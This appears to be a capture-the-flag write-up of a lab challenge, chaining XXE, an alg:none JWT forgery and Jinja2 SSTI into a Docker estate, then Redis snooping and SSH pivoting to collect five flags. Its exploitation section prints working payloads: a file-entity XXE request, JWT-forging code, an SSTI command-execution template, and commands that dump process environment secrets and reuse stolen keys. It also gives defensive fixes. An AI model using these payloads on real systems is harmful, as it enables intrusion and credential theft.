# OpenPorts (Kelvin Harbour) — XXE, `alg:none` JWT and SSTI into a container estate

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Off-board task (original CSC delivery) |
| **Category** | Web Exploitation (WX) |
| **Difficulty** | Proficient · 5 flags (off-board task) |
| **Target** | `10.7.56.133:3000` — Werkzeug/3.1.9 (Python 3.11.16) |
| **Flags** | 5 flags — `FLAG{KH_XXE_a3d92c7b1e4f60852c8907a5d3b1e920}`<br>`FLAG{KH_SSTI_5f8c2a1b9d3e7046af10b3c5e2d9f4a1}`<br>`FLAG{KH_ENVIRON_7d4b8f1e3c5a9207bf80e2d1a6b5c9f3}`<br>`FLAG{KH_ROTATION_2c9d5f1a8b3e6074af102b5c9e7d4f31}`<br>`FLAG{KH_STRONGROOM_9b1c7d5f3e2a4068ac05b9e3d1f7a2c48b64d0e5f9a3c6b2d8e0f4a1c7b3d9e5}` |

**Print edition:** [`pdf/openports-kelvin-harbour.pdf`](../pdf/openports-kelvin-harbour.pdf)

## TL;DR

Kelvin Harbour Freight's dispatch portal is a Flask app exposing three independent web flaws that
chain into a container estate: **XXE** in the manifest uploader, a **JWT verifier that accepts
`alg:none`**, and **Jinja2 SSTI** in the admin renderer — worth three of the five signed serials.
Internal port enumeration from the RCE shell found an unauthenticated Redis broker whose pub/sub
traffic leaked a Consul token; the Consul KV store held the fourth serial and an SSH key; an SSH
pivot into a second Docker network reached the `strongroom` host, whose `kh-audit` helper read the
root-only fifth serial.

## The brief

> *(The portal brief was not captured — the challenge is no longer on the ADFCSA-2026 Write-Ups board
> and is documented from the original event delivery.)* Kelvin Harbour Freight runs a dispatch portal
> whose landing page advertises three surfaces — an XML manifest uploader, a viewer JWT login, and an
> admin operations area — and whose recovery depends on recovering five signed serials that gate an
> audit chain across a multi-tier Docker estate.

**Flag format:** `FLAG{...}` (five signed serials) · **Skills:** Web Exploitation (WX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `http://10.7.56.133:3000/` |
| Service | Flask dispatch app (`kh-dispatch` v2.4.1) + Redis, Consul, and two further containers |
| Supplied artefacts | none |
| Credentials | none; a viewer JWT is issued by `/api/auth/login` |

The brief is a multi-flag estate where the challenge name itself — "OpenPorts" — points at internal
discovery as the real puzzle, not the web payloads. Five serials are spread across three web flaws
and two network pivots.

## Attack chain at a glance

```text
 [1] XXE                      POST /api/manifests/upload reads
      │  /etc/dispatch/manifest_signing_key.txt
      ├─▶ S-P-01  FLAG{KH_XXE_a3d92c7b1e4f60852c8907a5d3b1e920}
      ▼
 [2] JWT alg:none              /api/admin/render accepts {"role":"admin"} with an empty signature
      │  → SSTI → /opt/dispatch/flags/serial-02.txt
      ├─▶ S-P-02  FLAG{KH_SSTI_5f8c2a1b9d3e7046af10b3c5e2d9f4a1}
      ▼
 [3] SSTI RCE                  read /proc/<pid>/environ of the sync worker → SYNC_WORKER_TOKEN
      ├─▶ S-P-03  FLAG{KH_ENVIRON_7d4b8f1e3c5a9207bf80e2d1a6b5c9f3}
      ▼
 [4] Docker DNS + sweep        Redis 172.24.0.2:6379 → MONITOR/PSUBSCRIBE catches the catalogue's
      │  Consul token every 30 s ; GET /v1/kv/strongroom/serial_04_flag
      ├─▶ S-P-04  FLAG{KH_ROTATION_2c9d5f1a8b3e6074af102b5c9e7d4f31}
      ▼
 [5] SSH pivot                manifest-api → strongroom 172.25.0.3 as strongroom-op
      │  /root/protected_value
      └─▶ S-P-05  FLAG{KH_STRONGROOM_…}   (full value in the flag table)
```

## Reconnaissance

1. Port scan and landing page.

```bash
$ nmap -Pn -sT -p- --min-rate 3000 -T4 10.7.56.133
3000/tcp open — Werkzeug/3.1.9 Python/3.11.16
```

```text
$ curl -s -D - http://10.7.56.133:3000/
# Landing page advertises:
#   POST /api/manifests/upload      (XML manifest ingestion)
#   POST /api/auth/login            (viewer JWT)
#   /api/admin/                     (admin operations)
#   "Report bearer-token handling to ops-secops@kelvinharbour.example"
```

**Read:** the landing page names three endpoints and literally warns about "bearer-token handling" —
a direct pointer at the JWT verifier, while the XML upload endpoint is the obvious XXE surface.

2. Status and directory brute-force.

```bash
$ curl -s http://10.7.56.133:3000/api/status
{"build":"v2.4.1-dispatch","service":"kh-dispatch","status":"ok"}

$ gobuster dir -u http://10.7.56.133:3000/api/ -w /usr/share/wordlists/dirb/common.txt
# /api/status 200 ; /api/admin/render 405 (exists, POST only)
```

**Read:** `/api/admin/render` exists but is POST-only — the admin surface behind the JWT gate.

## The investigation

### Vulnerability 1 — XXE in the manifest uploader

`POST /api/manifests/upload` parses attacker XML with lxml configured for external entities
(`load_dtd=True, resolve_entities=True, no_network=False`), then echoes the parsed tree back inside
the `content` field — a file-entity payload is expanded and returned to the caller.

### Vulnerability 2 — `alg:none` accepted by the admin JWT verifier

`/api/auth/login` returns an HS256 viewer token keyed with `viewer-portal-signing-key-2024q1`, but
the hand-rolled verifier keeps a legacy shim: `if alg == "none": pass` (no signature verification).
A token with `{"alg":"none"}`, an empty signature and `{"role":"admin"}` authenticates to
`/api/admin/render`.

### Vulnerability 3 — Jinja2 SSTI in `/api/admin/render`

The admin renderer builds templates from the request body with a raw Jinja environment
(`Environment(loader=BaseLoader(), autoescape=False)`), so `{{ cycler.__init__.__globals__.os.popen('id').read() }}`
executes Python as `dispatch-svc`.

### The estate beyond the web app

The three web flaws were only half the board. The challenge name — OpenPorts — signalled that the
real puzzle was internal discovery. Once RCE landed as `dispatch-svc`, the task shifted from payloads
to topology: what else answers on the Docker networks, and where does the remaining data actually
live? Docker's embedded DNS (`getent hosts`) gave the first names, and an asynchronous TCP sweep
filled in the addresses. The pattern that emerged was deliberate: the serials are not all in files
you can read with one bug — S-P-04 travels through a pub/sub channel every thirty seconds, and S-P-05
sits behind a network hop that is invisible from the first container. The web exploitation was the
key that opened the door, not the whole answer.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Reading `/proc/*/environ` via XXE | lxml `Char 0x0 out of allowed range` | XXE cannot read NUL-separated files; the RCE shell is the right tool |
| HS256 JWT with guessed secrets + a `kid`-traversal trick | rejected | the unsigned `alg:none` path is the intended one |
| Judging Redis by `KEYS *` / `DBSIZE` | empty in all 16 DBs | the serial arrives via pub/sub every 30 s, not stored keys |
| Reaching `172.25.0.0/24` from the dispatch container | unreachable | Docker bridge isolation hides the second network; scan from `manifest-api` itself |

The pattern: the web flaws were the entry, but the estate's real defence was network segmentation and
transient data. Two of the dead ends (NUL-separated `/proc`, empty Redis) were deliberate — the
serial was in the one place the obvious tool cannot read.

## The breakthrough

The challenge name was the pointer. Once RCE landed, the puzzle stopped being about payloads and became
about *what else answers on the Docker networks*. Docker's embedded DNS (`getent hosts`) plus an
async sweep exposed the hidden tiers — and Redis, though empty of keys, was carrying the Consul token
in transit. Watching traffic instead of attacking the store was the decisive turn. It is also a reminder that an empty data store is not an empty service:
`DBSIZE 0` looked like a dead end, but `MONITOR` showed the value flowing through it every thirty
seconds.

## Exploitation

### 1. XXE → S-P-01

```bash
curl -s http://10.7.56.133:3000/api/manifests/upload \
  -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE m [<!ENTITY x SYSTEM "file:///etc/dispatch/manifest_signing_key.txt">]>
<manifest><note>&x;</note></manifest>'
```

Response `content` contained:

```text
FLAG{KH_XXE_a3d92c7b1e4f60852c8907a5d3b1e920}
```

### 2. Forge an admin JWT

```python
import base64, json
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
h = b64(json.dumps({"alg":"none","typ":"JWT","kid":"viewer-2024q1"},
                   separators=(',',':')).encode())
p = b64(json.dumps({"role":"admin","user":"admin"},
                   separators=(',',':')).encode())
token = f"{h}.{p}."          # empty signature
```

`POST /api/admin/render` with `Authorization: Bearer <token>` returned
`{"error":"template body required"}`, confirming the token was accepted (the signature check was
skipped before the role check).

### 3. SSTI → command execution

```json
{"template":"{{7*7}}"}                    -> {"rendered":"49"}
{"template":"{{ cycler.__init__.__globals__.os.popen('id').read() }}"}
                                           -> uid=1001(dispatch-svc) gid=999(dispatch-svc)
```

The source (`/opt/dispatch/app.py` and `/entrypoint.sh`) maps the remaining two local serials:

```bash
cat /opt/dispatch/flags/serial-02.txt
# FLAG{KH_SSTI_5f8c2a1b9d3e7046af10b3c5e2d9f4a1}

for p in /proc/[0-9]*; do
  grep -qa sync_worker "$p/cmdline" 2>/dev/null && tr '\0' '\n' < "$p/environ"
done
# SYNC_WORKER_TOKEN=FLAG{KH_ENVIRON_7d4b8f1e3c5a9207bf80e2d1a6b5c9f3}
```

(XXE cannot read `/proc/*/environ` — it is NUL-separated and lxml rejects `0x0` — so the SSTI shell
is the right place to read it.)

### 4. Internal enumeration → Redis → Consul → S-P-04

From the dispatch container's shell:

```bash
cat /etc/hosts; getent hosts pubsub manifest-api
# pubsub       172.24.0.2
# manifest-api 172.24.0.5
```

An async sweep of the Docker networks found:

```text
172.24.0.2 [6379]      Redis 7.4.11, protected-mode no, default user nopass
172.24.0.3 [3000]      this dispatch container
172.24.0.4 [8500]      catalogue (Consul-compatible API)
172.24.0.5 [22,7080]   manifest-api container
```

The Redis instance was empty (`DBSIZE 0` in all 16 DBs), so instead of attacking it we watched
traffic. `MONITOR` (or `PSUBSCRIBE *`) showed a `redis-py` client on `172.24.0.4` publishing every
30 s:

```json
PUBLISH catalogue/rotation
{"issued_at":"2026-11-24T22:42:35Z","catalogue_host":"catalogue:8500",
 "consul_token":"kh-catalogue-token-20260901","cadence_seconds":30}
```

With the leaked token:

```bash
curl -s -H 'X-Consul-Token: kh-catalogue-token-20260901' \
     'http://catalogue:8500/v1/kv/strongroom/serial_04_flag'
```

```json
{"key":"strongroom/serial_04_flag",
 "value":"FLAG{KH_ROTATION_2c9d5f1a8b3e6074af102b5c9e7d4f31}"}
```

The same KV namespace also returned `strongroom/operator_ssh_key` (the `strongroom-op` private key).
Probing a non-existent key (`/v1/kv/audit`) returns the list of available keys — handy enumeration.

### 5. SSH pivot → strongroom → S-P-05

The dispatch user's SSH key reaches `manifest-api`:

```bash
ssh -i /home/dispatch-svc/.ssh/id_ed25519 syncworker@manifest-api 'id'
# uid=1005(syncworker)
```

`manifest-api` is dual-homed (`172.24.0.5` + `172.25.0.2`) and Docker bridge isolation hides its
second network from the dispatch container. A scan run *from* `manifest-api` found
`172.25.0.3:22` (`strongroom`). The operator key recovered from Consul (also present as
`/tmp/sr_key` on `manifest-api`, comment `strongroom-op@strongroom`) authenticates as
`strongroom-op`. `/entrypoint.sh` shows the last flag is written to root-only `/root/protected_value`,
and `/usr/local/bin/kh-audit <path>` reads it with elevated file access:

```bash
ssh -i /tmp/sr_key strongroom-op@strongroom 'kh-audit /root/protected_value'
```

```text
FLAG{KH_STRONGROOM_9b1c7d5f3e2a4068ac05b9e3d1f7a2c48b64d0e5f9a3c6b2d8e0f4a1c7b3d9e5}
```

## Capturing the flag

```text
FLAG{KH_XXE_a3d92c7b1e4f60852c8907a5d3b1e920}
FLAG{KH_SSTI_5f8c2a1b9d3e7046af10b3c5e2d9f4a1}
FLAG{KH_ENVIRON_7d4b8f1e3c5a9207bf80e2d1a6b5c9f3}
FLAG{KH_ROTATION_2c9d5f1a8b3e6074af102b5c9e7d4f31}
FLAG{KH_STRONGROOM_9b1c7d5f3e2a4068ac05b9e3d1f7a2c48b64d0e5f9a3c6b2d8e0f4a1c7b3d9e5}
```

Validation: each serial arrived from a distinct source (file read, file read, process environment,
KV store, elevated file read) and each matched the `FLAG{KH_<stage>_…}` pattern the landing page's
"five signed serials" implied.

## Flags

| Serial | Marker | Location |
|---|---|---|
| S-P-01 | `FLAG{KH_XXE_a3d92c7b1e4f60852c8907a5d3b1e920}` | `/etc/dispatch/manifest_signing_key.txt` via XXE |
| S-P-02 | `FLAG{KH_SSTI_5f8c2a1b9d3e7046af10b3c5e2d9f4a1}` | `/opt/dispatch/flags/serial-02.txt` via SSTI RCE |
| S-P-03 | `FLAG{KH_ENVIRON_7d4b8f1e3c5a9207bf80e2d1a6b5c9f3}` | `SYNC_WORKER_TOKEN` in sync-worker `/proc/<pid>/environ` |
| S-P-04 | `FLAG{KH_ROTATION_2c9d5f1a8b3e6074af102b5c9e7d4f31}` | Consul KV `strongroom/serial_04_flag` (token leaked via Redis pub/sub) |
| S-P-05 | `FLAG{KH_STRONGROOM_9b1c7d5f3e2a4068ac05b9e3d1f7a2c48b64d0e5f9a3c6b2d8e0f4a1c7b3d9e5}` | `/root/protected_value` on `strongroom` via `kh-audit` |

## How we solved it — reasoning

1. **Fingerprint first, then trust the landing page.** The page named three endpoints and warned about
   bearer-token handling; that plus the XML upload made XXE and a JWT bypass the two likely intended
   paths — both paid off immediately.
2. **XXE told us the deployment shape.** Reading `/etc/passwd` revealed `dispatch-svc` (uid 1001) and
   `/etc/dispatch`, which mapped onto the entrypoint's "manifest signing key on disk" comment. S-P-01
   was a file read, not an exploit chain.
3. **The verifier's `alg:none` shim was visible in the 401/400 differential.** A viewer token returned
   `401 admin token required`; an unsigned `{"alg":"none","role":"admin"}` token advanced to
   `400 template body required` — proof the signature check was skipped before the role check.
4. **SSTI replaced blind file-read.** After RCE, `/entrypoint.sh` named the exact files and explained
   why `/proc/<pid>/environ` was the only copy of S-P-03 — a deliberate dead end worth documenting.
5. **Ports were the puzzle, not the payload.** Docker DNS plus a network sweep exposed the second and
   third tiers. Redis was empty, so the data had to be in transit — `MONITOR`/`PSUBSCRIBE *` captured
   the rotating catalogue message and the leaked `consul_token`.
6. **Isolation was the last obstacle.** `172.25.0.0/24` is only visible from `manifest-api`, so the
   solve required using SSH as a jump host and re-scanning from there. The `kh-audit` helper is the
   "audit chain" gate: a root-owned file readable only through that binary.

What distinguished this box from a single-vulnerability challenge was that the web flaws were the
cheapest part. The three app bugs (XXE, `alg:none`, SSTI) fell within minutes because the landing
page advertised them; the remaining two serials took real effort because they were gated by network
topology and transient data rather than by code. The general rule the challenge was teaching: after
any foothold in a container, enumerate DNS, routes and listeners before deepening the exploit, and
assume the interesting data is in motion or on a host you cannot yet see.

## Traps and gotchas

- **XXE cannot read NUL-separated files** — lxml reports `Char 0x0 out of allowed range` for
  `/proc/*/environ` and `/proc/*/cmdline`; use the RCE shell instead.
- **`alg:none` needs the right shape** — base64url without padding and an empty signature segment
  (`h.p.`).
- **Do not judge Redis by `KEYS *`** — the instance is intentionally empty; the serial arrives via
  pub/sub every 30 seconds.
- **The Consul API is a mock** — `/v1/status/leader` answers `10.10.20.20:8500`, most endpoints 404,
  and `/v1/kv/<unknown>` returns a list of valid keys; read that list before brute-forcing names.
- **Docker bridge isolation breaks naive pivoting** — scan from `manifest-api` itself, not from the
  dispatch container.
- **Leftover build artefacts are fair game** — `manifest-api:/tmp/sr_key` is the same operator key
  the Consul KV exposes.

## Defending against this

- Configure the XML parser with `resolve_entities=False` and disable DTD loading, or reject any
  document with a `<!DOCTYPE`.
- Remove the `alg:none` legacy shim and pin accepted algorithms; reject tokens with an empty
  signature.
- Never render user-supplied templates with `autoescape=False` or a raw Jinja environment; sandbox or
  avoid server-side template rendering entirely.
- Require authentication on Redis (or bind to the private network), and never publish secrets through
  pub/sub channels that an unauthenticated `MONITOR`/`PSUBSCRIBE` can observe.
- Segment the estate so a single container cannot enumerate or pivot into the next network, and make
  root-only files reachable only through an audited, least-privilege helper.
- Disable or authenticate Redis (`requirepass`/ACL) and never publish secrets over pub/sub channels
  that an unauthenticated `MONITOR` or `PSUBSCRIBE` client can observe.

## Appendix — IOC / command table

| Stage | Command | Yield |
|---|---|---|
| XXE | `POST /api/manifests/upload` with file entity | S-P-01 |
| JWT | `alg:none` token → `POST /api/admin/render` | admin access |
| SSTI | `{{ cycler.__init__.__globals__.os.popen('id').read() }}` | RCE as `dispatch-svc` |
| Redis | `MONITOR` / `PSUBSCRIBE *` | `consul_token` every 30 s |
| Consul | `GET /v1/kv/strongroom/serial_04_flag` | S-P-04 |
| SSH | `ssh strongroom-op@strongroom 'kh-audit /root/protected_value'` | S-P-05 |

## Tags

`xxe`, `jwt`, `alg-none`, `ssti`, `jinja2`, `redis`, `pubsub`, `consul`, `docker-network`, `port-scan`, `ssh-pivot`, `privilege-escalation`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.7.56.133), which expired at the end of the event; transcripts are the ones captured during the
solve. This challenge is not present on the ADFCSA 2026 Write-Ups board and is documented from the
original event delivery.*
